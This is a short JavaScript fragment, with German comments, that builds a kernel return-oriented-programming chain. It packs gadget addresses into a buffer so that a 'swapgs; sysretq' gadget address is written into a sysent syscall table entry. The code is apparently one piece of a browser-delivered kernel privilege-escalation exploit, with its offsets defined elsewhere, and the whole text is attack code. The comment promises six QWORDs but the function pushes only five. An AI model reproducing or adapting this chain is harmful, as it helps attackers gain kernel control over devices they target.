window.KerRop = {
    buildChain: function() {
        let chain = new ArrayBuffer(48); // 6 QWORDs für die Sysent Overwrite Kette
        let view = new DataView(chain);
        let offset = 0;
        const push = (val) => { view.setBigUint64(offset, BigInt(val), true); offset += 8; };

        // 1. Wert laden (Adresse des swapgs; sysretq Gadgets)
        push(KerOffsets.POP_RAX_RET);
        push(KerOffsets.SWAPGS_SYSRETQ);
        
        // 2. Ziel-Adresse laden (Sysent Table Eintrag)
        push(KerOffsets.POP_RBX_RET);
        push(KerOffsets.TARGET_WRITE);
        
        // 3. Write ausführen: schreibt swapgs;sysretq in die Sysent Table
        push(KerOffsets.MOV_RBX_RAX_RET);

        return new Uint8Array(chain);
    }
}
